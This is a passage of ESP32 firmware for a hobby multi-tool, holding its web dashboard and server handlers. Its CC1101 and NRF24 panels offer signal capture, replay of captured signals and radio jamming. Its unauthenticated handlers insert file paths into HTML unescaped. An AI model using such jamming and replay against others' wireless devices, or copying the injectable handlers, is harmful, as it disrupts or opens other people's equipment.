        <div class="tab-panel active" id="cc-dashboard">
          <div style="display:flex;align-items:center;justify-content:space-between;flex-wrap:wrap;gap:12px;margin-bottom:20px">
            <div>
              <div class="freq-display" id="ccFreq">433.920</div>
              <div class="freq-unit">MHz</div>
            </div>
            <div class="freq-controls">
              <button class="freq-btn" data-delta="-1" title="-1 MHz">−1</button>
              <button class="freq-btn" data-delta="-0.1" title="-100 kHz">−.1</button>
              <button class="freq-btn" data-delta="0.1" title="+100 kHz">+.1</button>
              <button class="freq-btn" data-delta="1" title="+1 MHz">+1</button>
            </div>
          </div>

          <div class="slider-wrap">
            <span class="slider-label">Мощность</span>
            <input type="range" id="ccPower" min="-30" max="10" value="10">
            <span class="slider-value" id="ccPowerVal">10</span>
            <span class="slider-unit">dBm</span>
          </div>

          <div class="slider-wrap" style="margin-top:12px">
            <span class="slider-label">Модуляция</span>
            <select id="ccMod" class="btn sm" style="flex:1;text-align:center">
              <option value="3" selected>ASK/OOK</option>
              <option value="0">2FSK</option>
              <option value="1">GFSK</option>
              <option value="4">4FSK</option>
              <option value="7">MSK</option>
            </select>
          </div>

          <div class="grid" style="margin-top:16px">
            <button class="btn primary" id="ccRx" data-mode="rx">📥 RX Захват</button>
            <button class="btn danger" id="ccJam" data-mode="jam">🌊 Jam</button>
            <button class="btn" id="ccStop" data-mode="stop" style="display:none">■ Стоп</button>
          </div>
        </div>

        <div class="tab-panel" id="cc-spectrum">
          <div class="wf-shell" style="height:260px"><canvas id="ccSpec" width="128" height="64"></canvas></div>
          <div class="grid" style="margin-top:12px"><button class="btn primary" id="ccSpecRefresh">🔄 Обновить</button><button class="btn" id="ccSpecReset">🗑 Сброс</button></div>
        </div>

        <div class="tab-panel" id="cc-captures">
          <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:12px">
            <span style="font-size:var(--font-size-sm);color:var(--muted)"><b id="capCount">0</b> захватов</span>
            <div class="grid" style="gap:8px"><button class="btn sm" id="capReplayAll">▶ Все</button><button class="btn danger sm" id="capClear">🗑 Очистить</button></div>
          </div>
          <div class="capture-list" id="capList"></div>
        </div>
      </div>
    </section>

    <!-- Connection -->
    <section class="card section"><h2><span class="icon">🔗</span>Подключение</h2>
      <div class="stat" style="margin-bottom:16px"><small>Текущая сеть</small><b id="ssid">—</b></div>
      <details><summary>Настроить Wi-Fi</summary>
        <form id="wifiForm" class="grid" style="gap:12px;margin-top:12px">
          <div class="input-row" style="margin:0"><label>SSID</label><input id="wifiSsid" value="" required maxlength="32"></div>
          <div class="input-row" style="margin:0"><label>Пароль</label><input id="wifiPass" type="password" maxlength="63" placeholder="Оставьте пустым для открытой сети"></div>
          <button class="btn primary" type="submit" style="grid-column:1/-1">💾 Сохранить и подключить</button>
        </form>
        <p class="note" style="margin-top:12px">Если связь пропадёт — сеть <b>cheatalka</b> (см. WEB_AP_PASSWORD) → <b>192.168.4.1</b></p>
      </details>
    </section>
  </div>
</div>

<footer class="footer-links">
  <a href="/files">📁 Файлы</a>
  <a href="/passwords">🔐 Пароли</a>
  <a href="/pet">🐾 Тамагочи</a>
  <a href="/wol">🌐 WoL</a>
  <span>ESP32-C3 SuperMini</span>
</footer>
</main><div id="toast"></div>

<script>
// ===== UTILS =====
const $=id=>document.getElementById(id),$$=sel=>document.querySelectorAll(sel);
const oled=$('oled'),octx=oled.getContext('2d'),wf=$('wf'),wctx=wf.getContext('2d');
const ccSpec=$('ccSpec'),ccSpecCtx=ccSpec?.getContext('2d');
const oimg=octx.createImageData(128,64),wimg=wctx.createImageData(128,64),ccSpecImg=ccSpecCtx?.createImageData(128,64);
let toastTimer,screenBusy=false,wfBusy=false,ccSpecBusy=false;

// ===== TOAST =====
function toast(t){$('toast').textContent=t;$('toast').classList.add('show');clearTimeout(toastTimer);toastTimer=setTimeout(()=>$('toast').classList.remove('show'),1800)}

// ===== API =====
async function api(path,opts={}){try{const r=await fetch(path,{cache:'no-store',...opts});return r.ok?r:Promise.reject()}catch(e){toast('Нет связи с ESP');throw e}}
async function key(k){await api('/api/key?key='+k)}
async function action(a,v){await api('/api/action?do='+a+(v===undefined?'':'&value='+v));setTimeout(refreshStatus,120)}
async function post(path,data){return api(path,{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:new URLSearchParams(data)})}

// ===== UI HELPERS =====
function bindKeys(){$$('[data-key]').forEach(b=>b.onclick=()=>key(b.dataset.key))}
function bindActions(){$$('[data-action]').forEach(b=>b.onclick=()=>action(b.dataset.action,b.dataset.value))}

let lastTabId = {};
function showTab(containerId,tabId){
  const tabsContainer = $(containerId);
  if(!tabsContainer) return;
  
  // Find the sibling .tab-panels container
  const panelsContainer = tabsContainer.nextElementSibling;
  if(!panelsContainer || !panelsContainer.classList.contains('tab-panels')) return;
  
  const panels = panelsContainer.querySelectorAll('.tab-panel');
  const currentActive = panelsContainer.querySelector('.tab-panel.active');
  const targetPanel = panelsContainer.querySelector('[id$="-'+tabId+'"]');
  if(!targetPanel) return;
  
  // Determine direction for animation
  const tabs = Array.from(tabsContainer.querySelectorAll('.tab-btn'));
  const currentIdx = tabs.findIndex(b=>b.classList.contains('active'));
  const targetIdx = tabs.findIndex(b=>b.dataset.tab===tabId);
  const direction = targetIdx > currentIdx ? 'right' : 'left';
  
  // Update tab buttons
  $$('#'+containerId+' .tab-btn').forEach(b=>b.classList.toggle('active',b.dataset.tab===tabId));
  
  // Animate panels
  panels.forEach(p=>{
    p.classList.remove('active','slide-left','slide-right');
    if(p===targetPanel){
      p.classList.add('active');
    }else if(p===currentActive){
      p.classList.add(direction==='right' ? 'slide-left' : 'slide-right');
    }
  });
  
  lastTabId[containerId] = tabId;
}

// ===== OLED =====
function renderOledFrame(b){
  for(let y=0;y<64;y++)for(let x=0;x<128;x++){
    const on=(b[(y>>3)*128+x]&(1<<(y&7)))!==0,i=(y*128+x)*4;
    oimg.data[i]=on?183:5;oimg.data[i+1]=on?243:12;oimg.data[i+2]=on?90:8;oimg.data[i+3]=255}
  octx.putImageData(oimg,0,0);
}
async function drawScreen(){
  if(screenBusy)return;screenBusy=true;
  try{const r=await fetch('/api/screen?'+Date.now(),{cache:'no-store'}),b=new Uint8Array(await r.arrayBuffer());
    if(b.length===1024)renderOledFrame(b);
  }catch(e){}finally{screenBusy=false}
}
async function startScreenStream(){
  while(true){
    try{
      const r=await fetch('http://'+location.hostname+':81/screen',{cache:'no-store'});
      if(!r.ok||!r.body)throw new Error('no stream');
      const reader=r.body.getReader();
      const frame=new Uint8Array(1024);
      let pos=0;
      while(true){
        const {value,done}=await reader.read();
        if(done)break;
        let off=0;
        while(off<value.length){
          const take=Math.min(1024-pos,value.length-off);
          frame.set(value.subarray(off,off+take),pos);
          pos+=take;off+=take;
          if(pos===1024){renderOledFrame(frame);pos=0;}
        }
      }
    }catch(e){
      await drawScreen();
      await new Promise(res=>setTimeout(res,400));
    }
  }
}

// ===== NRF WATERFALL =====
async function drawWaterfall(){
  if(wfBusy)return;wfBusy=true;
  try{const r=await fetch('/api/spectrum?'+Date.now(),{cache:'no-store'}),b=new Uint8Array(await r.arrayBuffer());
    if(b.length!==8064)return;
    for(let ch=0;ch<126;ch++)for(let y=0;y<64;y++){
      const v=b[ch*64+y],i=(y*128+ch)*4;
      if(v>40){wimg.data[i]=183;wimg.data[i+1]=243;wimg.data[i+2]=90}
      else if(v>20){wimg.data[i]=100;wimg.data[i+1]=200;wimg.data[i+2]=80}
      else if(v>5){wimg.data[i]=40;wimg.data[i+1]=120;wimg.data[i+2]=60}
      else{wimg.data[i]=5;wimg.data[i+1]=12;wimg.data[i+2]=8}
      wimg.data[i+3]=255}
    wctx.putImageData(wimg,0,0)
  }catch(e){}finally{wfBusy=false}
}

// ===== CC1101 SPECTRUM =====
async function drawCCSpec(){
  if(!ccSpecCtx||ccSpecBusy)return;ccSpecBusy=true;
  try{const r=await fetch('/api/cc1101/spectrum?'+Date.now(),{cache:'no-store'}),b=new Uint8Array(await r.arrayBuffer());
    if(b.length!==128)return;
    for(let i=0;i<128;i++){
      const x=i*128/128,x2=x+1;const v=b[i];
      for(let y=0;y<64;y++){const i2=(y*128+x)*4;const h=v*63/255;
        if(y>=64-h){ccSpecImg.data[i2]=v>180?183:v>100?100:v>20?40:5;
          ccSpecImg.data[i2+1]=v>180?243:v>100?200:v>20?120:12;
          ccSpecImg.data[i2+2]=v>180?90:v>100?80:v>20?60:8;ccSpecImg.data[i2+3]=255}
        else{ccSpecImg.data[i2]=5;ccSpecImg.data[i2+1]=12;ccSpecImg.data[i2+2]=8;ccSpecImg.data[i2+3]=255}
      }
    }
    ccSpecCtx.putImageData(ccSpecImg,0,0)
  }catch(e){}finally{ccSpecBusy=false}
}

// ===== STATUS =====
async function refreshStatus(){
  try{const s=await(await fetch('/api/status',{cache:'no-store'})).json();
    $('conn').textContent=s.connected?(s.ssid||'Wi-Fi')+' · online':'AP · ожидание Wi-Fi';
    $('state').textContent=s.state;$('ip').textContent=s.ip||'не подключено';
    $('heap').textContent=Math.round(s.heap/1024)+' KB';$('ssid').textContent=s.ssid;
    $('brightText').textContent=s.brightness;$('brightVal').textContent=s.brightness;
    if(document.activeElement!==$('brightness'))$('brightness').value=s.brightness;
    $('nrf').textContent=s.jam?'JAM · '+s.jamName:(s.nrf?'готов':'не найден / спит');
    $('channel').textContent=s.jam?s.channel+' · '+(2400+s.channel)+' MHz':'—';
    if(document.activeElement!==$('jamMode'))$('jamMode').value=s.jamMode;
    // CC1101 status
    if(s.cc) updateCCStatus(s.cc);
  }catch(e){$('conn').textContent='нет связи'}
}

// ===== CC1101 STATUS =====
function updateCCStatus(cc){
  $('ccFreq').textContent=cc.freq.toFixed(3);
  $('ccPower').value=cc.power;$('ccPowerVal').textContent=cc.power;
  $('ccMod').value=cc.mod;
  const badge=$('ccModeBadge');
  badge.textContent=cc.mode.toUpperCase();
  badge.className='cc-mode-badge '+cc.mode;
  if(cc.mode==='jam'||cc.mode==='rx'){$('ccStop').style.display='inline-flex';$('ccRx').style.display='none';$('ccJam').style.display='none'}
  else{$('ccStop').style.display='none';$('ccRx').style.display='inline-flex';$('ccJam').style.display='inline-flex'}
  if(document.activeElement!==$('ccPower'))$('ccPower').value=cc.power;
  if(document.activeElement!==$('ccMod'))$('ccMod').value=cc.mod;
  if(cc.captures!==undefined){
    $('capCount').textContent=cc.captures;
    if(cc.captures!==lastCapCount){lastCapCount=cc.captures;loadCaptures();}
  }
}

// ===== CAPTURES =====
let lastCapCount=-1;
async function loadCaptures(){
  try{const r=await(await fetch('/api/cc1101/captures',{cache:'no-store'})).json();renderCaptures(r.captures||[]);}catch(e){}
}
async function replayOne(i){
  await post('/api/cc1101/replay',{idx:i,repeat:1});
  toast('Сигнал отправлен');
}
function renderCaptures(list){
  const el=$('capList');if(!el)return;
  if(!list.length){el.innerHTML='<p style="color:var(--muted);text-align:center;padding:20px">Пусто. Включите RX для захвата.</p>';return}
  el.innerHTML=list.map((c,i)=>`<div class="capture-item" data-idx="${i}"><div class="info"><div class="freq">${c.name?c.name+' • ':''}${c.freq.toFixed(3)} MHz</div><div class="meta">${c.len}B • RSSI ${c.rssi} • LQI ${c.lqi}</div></div><div class="actions"><button class="btn xs" onclick="replayOne(${i})">▶</button><button class="btn xs" onclick="renameCap(${i},'${(c.name||'').replace(/'/g,"\\'")}')">✎</button><button class="btn xs" onclick="deleteCap(${i})">✕</button></div></div>`).join('');
}
async function renameCap(i,cur){
  const n=prompt('Новое имя захвата:',cur||('Sig #'+(i+1)));
  if(n===null)return;
  await post('/api/cc1101/capture_rename',{idx:i,name:n});
  loadCaptures();
}
async function deleteCap(i){
  if(!confirm('Удалить захват?'))return;
  await post('/api/cc1101/capture_delete',{idx:i});
  lastCapCount=-1;
  refreshStatus();
}

// ===== EVENT BINDINGS =====
function bindAll(){
  bindKeys();bindActions();
  $$('[data-tab]').forEach(b=>b.onclick=()=>showTab(b.closest('.tabs').id,b.dataset.tab));
  $('jamStart').onclick=()=>action('nrfstart',$('jamMode').value);
  $('brightness').oninput=e=>{$('brightText').textContent=$('brightVal').textContent=e.target.value};
  $('brightness').onchange=e=>action('brightness',e.target.value);
  $('wifiForm').onsubmit=async e=>{e.preventDefault();const p=new URLSearchParams({ssid:$('wifiSsid').value,pass:$('wifiPass').value});try{await post('/api/wifi',p);toast('Сохранено. ESP подключается…')}catch(e){toast('Запрос прерван')}};
  $('ccPower').oninput=e=>{$('ccPowerVal').textContent=e.target.value};
  $('ccPower').onchange=e=>post('/api/cc1101/power',{power:e.target.value});
  $('ccMod').onchange=e=>post('/api/cc1101/mode',{mode:e.target.value}); // используем mode для модуляции
  $$('.freq-btn').forEach(b=>b.onclick=()=>{const cur=parseFloat($('ccFreq').textContent);const next=cur+parseFloat(b.dataset.delta);post('/api/cc1101/freq',{freq:next.toFixed(3)})});
  $('ccRx').onclick=()=>post('/api/cc1101/mode',{mode:'rx'});
  $('ccJam').onclick=()=>post('/api/cc1101/mode',{mode:'jam'});
  $('ccStop').onclick=()=>post('/api/cc1101/mode',{mode:'stop'});
  $('ccSpecRefresh').onclick=()=>drawCCSpec();
  $('ccSpecReset').onclick=()=>{post('/api/cc1101/mode',{mode:'spec_reset'});drawCCSpec()};
  $('capReplayAll').onclick=()=>post('/api/cc1101/replay',{idx:-1,repeat:3});
  $('capClear').onclick=()=>{if(confirm('Очистить все захваты?'))post('/api/cc1101/mode',{mode:'clear'})};
  $('irBackBtn').onclick=()=>showTab('irTabs','brands');
}

function post(path,data){return api(path,{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:new URLSearchParams(data)})}

// ===== IR BRANDS/CODES =====
let irData=null,irCurCat=-1;
function renderIRBrands(){
  if(!irData)return;
  const cats=$('irCats'),grid=$('irBrands');if(!grid)return;
  if(cats&&irData.cats){
    cats.innerHTML=['Все',...irData.cats].map((c,i)=>{
      const cid=i-1;
      return `<button class="btn xs${irCurCat===cid?' primary':''}" data-cat="${cid}">${c}</button>`;
    }).join('');
    cats.querySelectorAll('button').forEach(b=>b.onclick=()=>{irCurCat=parseInt(b.dataset.cat);renderIRBrands()});
  }
  const filtered=irData.brands.map((b,i)=>({...b,idx:i})).filter(b=>irCurCat===-1||b.cat===irCurCat);
  grid.innerHTML=filtered.map(b=>`<button class="ir-brand-btn" data-brand="${b.idx}"><div class="name">${b.name}</div><div class="count">${b.catName||''} • ${b.codes.length}</div></button>`).join('');
  grid.querySelectorAll('.ir-brand-btn').forEach(b=>b.onclick=()=>{grid.querySelectorAll('.ir-brand-btn').forEach(x=>x.classList.remove('active'));b.classList.add('active');loadIRCodes(parseInt(b.dataset.brand))});
}
async function loadIRBrands(){
  try{irData=await(await fetch('/api/ir/brands',{cache:'no-store'})).json();
    renderIRBrands();
  }catch(e){toast('Ошибка загрузки IR')}
}
async function loadIRCodes(brandIdx){
  showTab('irTabs','codes');
  try{if(!irData)irData=await(await fetch('/api/ir/brands',{cache:'no-store'})).json();
    const b=irData.brands[brandIdx];if(!b)return;
    $('irCurrentBrand').textContent=(b.catName?b.catName+' · ':'')+b.name;
    const grid=$('irKeys');grid.innerHTML='';
    b.codes.forEach((c,i)=>{const btn=document.createElement('button');btn.className='ir-key'+(c.name==='Power'||c.name==='ON'?' primary':'');btn.textContent=c.name;btn.onclick=()=>post('/api/ir/send',{brand:brandIdx,code:i});grid.appendChild(btn)});
    const back=document.createElement('button');back.className='ir-key danger';back.style.gridColumn='span 4';back.textContent='← Назад к брендам';back.onclick=()=>showTab('irTabs','brands');grid.appendChild(back);
  }catch(e){toast('Ошибка кодов IR')}
}

// ===== INIT =====
bindAll();
loadIRBrands();
refreshStatus();
startScreenStream();
setInterval(()=>{const p=$('tab-nrf');if(p&&p.classList.contains('active'))drawWaterfall();},900);
setInterval(()=>{const p=$('tab-spectrum');if(p&&p.classList.contains('active'))drawCCSpec();},800);
setInterval(refreshStatus,2500);

// ===== WIFI FORM =====
$('wifiForm').onsubmit=async e=>{e.preventDefault();const p=new URLSearchParams({ssid:$('wifiSsid').value,pass:$('wifiPass').value});try{await post('/api/wifi',p);toast('Сохранено. ESP подключается…')}catch(e){toast('Запрос прерван')}};

</script></body></html>)HTML";

const char HTML_HEAD[] PROGMEM =
    "<!DOCTYPE html><html><head><meta charset='utf-8'>"
    "<meta name='viewport' content='width=device-width,initial-scale=1'>"
    "<title>Cheatalka</title>"
    "<style>body{font-family:Arial;background:#1a1a2e;color:#eee;padding:20px;max-width:800px;margin:auto}"
    "h1{color:#e94560}a{background:#e94560;color:#fff;padding:6px 12px;text-decoration:none;border-radius:5px;display:inline-block;margin:2px;font-size:14px}"
    "a:hover{background:#f47b8e}.card{background:#16213e;padding:15px;border-radius:8px;margin:10px 0}"
    "input,button,select{padding:8px;margin:4px;border-radius:5px;border:1px solid #444;background:#0f3460;color:#fff}"
    "button{background:#e94560;cursor:pointer}button:hover{background:#f47b8e}"
    "ul{padding-left:20px}li{margin:4px 0}"
    "textarea{width:100%;height:300px;background:#0f3460;color:#fff;border:1px solid #444;border-radius:5px;padding:8px;font-family:monospace}</style>"
    "</head><body>";

const char HTML_NAV[] PROGMEM =
    "<div><a href='/'>Главная</a><a href='/files'>Файлы</a><a href='/passwords'>Пароли</a><a href='/pet'>Тамагочи</a><a href='/wol'>WoL</a></div>";

String htmlHeader() { String h = FPSTR(HTML_HEAD); h += FPSTR(HTML_NAV); return h; }

void handleRoot() {
    server.sendHeader("Cache-Control", "no-store");
    server.send_P(200, "text/html; charset=utf-8", DASHBOARD_HTML);
}
void handleFilesPage() {
    String html = htmlHeader();
    html += F("<h1>Файлы</h1>");
    const char* folders[] = {"/books", "/macro", "/vault", "/config", "/"};
    const char* titles[]  = {"Книги", "Макросы", "Пароли", "Конфиг", "Корень"};
    for (int i = 0; i < 5; i++) {
        html += "<div class='card'><h2>" + String(titles[i]) + " (" + String(folders[i]) + ")</h2><ul>";
        File dir = LittleFS.open(folders[i]);
        int cnt = 0;
        if (dir) {
            File entry = dir.openNextFile();
            while (entry) {
                String name = entry.name();
                int lastSlash = name.lastIndexOf('/');
                if (lastSlash >= 0) name = name.substring(lastSlash + 1);
                String path = String(folders[i]);
                if (!path.endsWith("/")) path += "/";
                path += name;
                html += "<li><b>" + name + "</b> (" + String(entry.size()) + " б) ";
                html += "<a href='/view?path=" + path + "'>Открыть</a>";
                html += "<a href='/download?path=" + path + "'>Скачать</a>";
                html += "<a href='/delete?path=" + path + "' onclick='return confirm(\"Удалить?\")'>Удалить</a>";
                html += "</li>";
                cnt++;
                entry = dir.openNextFile();
            }
            dir.close();
        }
        if (cnt == 0) html += "<li><i>пусто</i></li>";
        html += "</ul></div>";
    }
    html += F("</body></html>");
    server.send(200, "text/html; charset=utf-8", html);
}
bool isSafePath(const String& path) {
    if (path.length() == 0) return false;
    if (path.indexOf("..") >= 0) return false;
    if (!path.startsWith("/")) return false;
    return true;
}

void handleViewFile() {
    String path = server.arg("path");
    if (!isSafePath(path) || !LittleFS.exists(path)) { server.send(404, "text/plain", "not found"); return; }
    File f = LittleFS.open(path, "r");
    if (!f) { server.send(500, "text/plain", "cannot open"); return; }
    String content = f.readString(); f.close();
    content.replace("&", "&amp;");
    content.replace("<", "&lt;");
    String html = htmlHeader();
    html += "<h1>" + path + "</h1>";
    html += "<div class='card'><form method='POST' action='/save'>";
    html += "<input type='hidden' name='path' value='" + path + "'>";
    html += "<textarea name='content'>" + content + "</textarea>";
    html += "<br><button type='submit'>Сохранить</button></form></div></body></html>";
    server.send(200, "text/html; charset=utf-8", html);
}
void handleSaveFile() {
    String path = server.arg("path");
    String content = server.arg("content");
    if (!isSafePath(path)) { server.send(400, "text/plain", "invalid path"); return; }
    File f = LittleFS.open(path, "w");
    if (!f) { server.send(500, "text/plain", "cannot write"); return; }
    f.print(content); f.close();
    server.sendHeader("Location", "/files"); server.send(302, "text/plain", "");
}
void handleDeleteFile() {
    String path = server.arg("path");
    if (!isSafePath(path)) { server.send(400, "text/plain", "invalid path"); return; }
    if (LittleFS.exists(path)) LittleFS.remove(path);
    loadBookList(); loadMacroList(); loadVault();
    server.sendHeader("Location", "/files"); server.send(302, "text/plain", "");
}
void handleDownload() {
    String path = server.arg("path");
    if (!isSafePath(path) || !LittleFS.exists(path)) { server.send(404, "text/plain", "not found"); return; }
    File f = LittleFS.open(path, "r");
    server.streamFile(f, "application/octet-stream"); f.close();
}
File uploadFile;
void handleUpload() {
    HTTPUpload& up = server.upload();
    if (up.status == UPLOAD_FILE_START) {
        String folder = server.hasArg("folder") ? server.arg("folder") : "/books";
        if (!isSafePath(folder)) folder = "/books";
        String fnName = up.filename;
        int sl = max(fnName.lastIndexOf('/'), fnName.lastIndexOf('\\'));
        if (sl >= 0) fnName = fnName.substring(sl + 1);
        fnName.replace("..", "");
        if (fnName.length() > 0) {
            String fn = folder + (folder.endsWith("/") ? "" : "/") + fnName;
            uploadFile = LittleFS.open(fn, "w");
        }
    } else if (up.status == UPLOAD_FILE_WRITE) {
        if (uploadFile) uploadFile.write(up.buf, up.currentSize);
    } else if (up.status == UPLOAD_FILE_END || up.status == UPLOAD_FILE_ABORTED) {
        if (uploadFile) uploadFile.close();
    }
}
void handleUploadDone() {
    server.sendHeader("Location", "/files"); server.send(302, "text/plain", "");
    loadBookList(); loadMacroList();
}
void handlePasswordsPage() {
    String html = htmlHeader();
    html += F("<h1>Менеджер паролей</h1>");
    html += F("<div class='card'><h2>Добавить пароль</h2>");
    html += F("<form method='POST' action='/addpassword'>");
    html += F("<input type='text' name='name' placeholder='Название' required>");
    html += F("<input type='text' name='password' placeholder='Пароль' required>");
    html += F("<button type='submit'>Добавить</button></form></div>");
    html += F("<div class='card'><h2>Записи</h2><ul>");
    for (int i = 0; i < vaultCount; i++) {
        html += "<li><b>" + vault[i].name + "</b> ";
        html += "<a href='/deletepassword?idx=" + String(i) + "' onclick='return confirm(\"Удалить?\")'>Удалить</a></li>";
    }
    if (vaultCount == 0) html += "<li><i>пусто</i></li>";
    html += F("</ul></div></body></html>");
    server.send(200, "text/html; charset=utf-8", html);
}
void handleAddPassword() {
    String name = server.arg("name"), pwd = server.arg("password");
    if (name.length() > 0 && pwd.length() > 0) addPassword(name, pwd);
    server.sendHeader("Location", "/passwords"); server.send(302, "text/plain", "");
}
void handleDeletePassword() {
    deletePassword(server.arg("idx").toInt());
    server.sendHeader("Location", "/passwords"); server.send(302, "text/plain", "");
}
void handlePetPage() {
    String html = htmlHeader();
    html += F("<h1>Тамагочи</h1><div class='card'>");
    if (!pet.alive) {
        html += F("<h2>Питомец умер...</h2>");
    } else {
        html += "<p>Голод: " + String(pet.hunger) + "/100</p>";
        html += "<p>Счастье: " + String(pet.happy) + "/100</p>";
        html += "<p>Энергия: " + String(pet.energy) + "/100</p>";
        html += "<p>Возраст: " + String(pet.ageMin) + " мин</p>";
        html += "<p>Спит: " + String(pet.sleeping ? "да" : "нет") + "</p>";
        html += F("<a href='/petaction?a=0'>Покормить</a>");
        html += F("<a href='/petaction?a=1'>Поиграть</a>");
        html += F("<a href='/petaction?a=2'>Сон</a>");
        html += F("<a href='/petaction?a=3'>Умыть</a>");
        html += F("<a href='/petaction?a=4' onclick=\"return confirm('Сбросить?')\">Новый</a>");
    }
    html += F("</div></body></html>");
    server.send(200, "text/html; charset=utf-8", html);
}
void handlePetAction() {
    int a = server.arg("a").toInt();
    if (a == 4) { LittleFS.remove(PET_FILE); petInit(); }
    else petAction(a);
    server.sendHeader("Location", "/pet"); server.send(302, "text/plain", "");
}
void handleWolPage() {
    String html = htmlHeader();
    html += F("<h1>WoL сети</h1>");
    html += F("<div class='card'><h2>Добавить</h2>");
    html += F("<form method='POST' action='/wol/add'>");
    html += F("<input type='text' name='ssid' placeholder='SSID' required>");
    html += F("<input type='text' name='pass' placeholder='Пароль'>");
    html += F("<button type='submit'>Добавить</button></form></div>");
    html += F("<div class='card'><h2>Сохранённые</h2><ul>");
    for (int i = 0; i < wolNetworkCount; i++) {
        html += "<li><b>" + wolNetworks[i].ssid + "</b> ";
        html += "<a href='/wol/del?idx=" + String(i) + "'>Удалить</a></li>";
    }
    if (wolNetworkCount == 0) html += "<li><i>пусто</i></li>";
    html += F("</ul></div></body></html>");
    server.send(200, "text/html; charset=utf-8", html);
}
void handleWolAdd() {
    String ssid = server.arg("ssid");
    String pass = server.arg("pass");
    if (ssid.length() > 0) { wolAddNetwork(ssid, pass); wolLoadNetworks(); }
    server.sendHeader("Location", "/wol"); server.send(302, "text/plain", "");
}
void handleWolDel() {
    int idx = server.arg("idx").toInt();
    wolDeleteNetwork(idx);
    wolLoadNetworks();
    server.sendHeader("Location", "/wol"); server.send(302, "text/plain", "");
}
// ---------- Web API: живой OLED, кнопки и быстрые действия ----------
String webStateName() {
    switch (state) {
        case ST_MENU: return "Главное меню";
        case ST_WEB: return "Web Control";
        case ST_VISUAL_MENU: return "Выбор визуала";
        case ST_VISUAL_RUN: return "Визуал";
        case ST_GAMES_MENU: return "Игры";
        case ST_GAME_SNAKE: return "Змейка";
        case ST_GAME_REACTION: return "Реакция";
        case ST_GAME_DICE: return "Кубик";
        case ST_GAME_FLAPPY: return "Flappy";
        case ST_GAME_TAMAGOCHI: return "Тамагочи";
        case ST_NRF_MENU: return "NRF24";
        case ST_NRF_SPECTRUM: return "NRF24 · спектр";
        case ST_NRF_SNIFFER: return "NRF24 · сниффер";
        case ST_NRF_JAM: return "NRF24 · jammer";
        case ST_BLE_REMOTE: return "BT Remote";
        case ST_SETTINGS: return "Настройки";
        case ST_READER_LIST: case ST_READER_VIEW: return "Читалка";
        case ST_MACRO_LIST: return "Макросы";
        case ST_WOL_NETWORKS: case ST_WOL_MENU: case ST_WOL_SCAN:
        case ST_WOL_DEVICES: case ST_WOL_SAVED: return "Wake-on-LAN";
        default: return "Wi-Fi / система";
    }
}

String jsonEscape(const String& s) {
    String out;
    for (size_t i = 0; i < s.length(); i++) {
        char c = s[i];
        if (c == '"' || c == '\\') out += '\\';
        if (c == '\n') out += ' ';
        else out += c;
    }
    return out;
}

void handleApiStatus() {
    bool connected = WiFi.status() == WL_CONNECTED;
    String json = "{";
    json += "\"connected\":" + String(connected ? "true" : "false");
    json += ",\"ip\":\"" + (connected ? WiFi.localIP().toString() : "") + "\"";
    json += ",\"apip\":\"" + WiFi.softAPIP().toString() + "\"";
    json += ",\"ssid\":\"" + jsonEscape(webSsid) + "\"";
    json += ",\"heap\":" + String(ESP.getFreeHeap());
    json += ",\"state\":\"" + jsonEscape(webStateName()) + "\"";
    json += ",\"brightness\":" + String(brightness);
    json += ",\"nrf\":" + String(nrfReady ? "true" : "false");
    json += ",\"jam\":" + String(nrfJamActive ? "true" : "false");
    json += ",\"jamMode\":" + String(nrfJamMode);
    json += ",\"jamName\":\"" + String(nrfJamModeName(nrfJamMode)) + "\"";
    json += ",\"channel\":" + String(nrfJamChannel);
    const char* ccModeName = "idle";
    if (ccMode == CC_RX) ccModeName = "rx";
    else if (ccMode == CC_TX) ccModeName = "tx";
    else if (ccMode == CC_JAMMER) ccModeName = "jam";
    else if (ccMode == CC_SPECTRUM) ccModeName = "spec";
    json += ",\"cc\":{\"freq\":" + String(ccFreq, 3);
    json += ",\"mode\":\"" + String(ccModeName) + "\"";
    json += ",\"power\":" + String(ccPower);
    json += ",\"mod\":" + String(ccModulation);
    json += ",\"captures\":" + String(ccCaptureCount) + "}";
    json += "}";
    server.sendHeader("Cache-Control", "no-store");
    server.send(200, "application/json; charset=utf-8", json);
}

void handleApiScreen() {
    // U8G2 ..._F_ хранит полный кадр 1024 байта, 8 вертикальных пикселей на байт.
    server.client().setNoDelay(true);
    server.setContentLength(1024);
    server.sendHeader("Cache-Control", "no-store");
    server.send(200, "application/octet-stream", "");
    server.client().write(u8g2.getBufferPtr(), 1024);
}

void handleApiSpectrum() {
    // 126 каналов × 64 строки = 8064 байт (сырые значения 0..63)
    server.setContentLength(8064);
    server.sendHeader("Cache-Control", "no-store");
    server.send(200, "application/octet-stream", "");
    server.client().write((const uint8_t*)nrfLevelHistory, 8064);
}

void webWakeScreen() {
    lastActivityMs = millis();
    screenOn = true;
    u8g2.setPowerSave(0);
    u8g2.setContrast(brightness);
}

void handleApiKey() {
    String key = server.arg("key");
    Button* button = nullptr;
    if (key == "up") button = &btnUp;
    else if (key == "down") button = &btnDown;
    else if (key == "enter") button = &btnEnter;
    else if (key == "back") button = &btnBack;
    else if (key == "menu") {
        if (nrfJamActive) nrfJamStop();
        state = ST_MENU;
        needsRedraw = true;
        webWakeScreen();
        server.send(200, "application/json", "{\"ok\":true}");
        return;
    }
    if (!button) { server.send(400, "application/json", "{\"ok\":false}"); return; }
    webWakeScreen();
    button->shortPressFlag = true; // server.handleClient() вызывается до switch(state)
    server.send(200, "application/json", "{\"ok\":true}");
}

void handleApiAction() {
    String action = server.arg("do");
    int value = server.arg("value").toInt();
    bool ok = true;
    webWakeScreen();

    if (action == "visual" && value >= 0 && value < visualCount) {
        visualType = (VisualType)value;
        animReset();
        state = ST_VISUAL_RUN;
        needsRedraw = false;
    } else if (action == "game" && value >= 0 && value <= 4) {
        if (value == 0) { state = ST_GAME_SNAKE; snakeInit(); }
        else if (value == 1) { state = ST_GAME_REACTION; reactionInit(); }
        else if (value == 2) { state = ST_GAME_DICE; diceInit(); }
        else if (value == 3) { state = ST_GAME_FLAPPY; flapyInit(); }
        else { petInit(); state = ST_GAME_TAMAGOCHI; }
        needsRedraw = true;
    } else if (action == "pet" && value >= 0 && value <= 4) {
        if (value == 4) { LittleFS.remove(PET_FILE); petInit(); }
        else petAction(value);
        state = ST_GAME_TAMAGOCHI;
        needsRedraw = true;
    } else if (action == "brightness") {
        brightness = constrain(value, 0, 255);
        currentContrast = brightness;
        u8g2.setContrast(brightness);
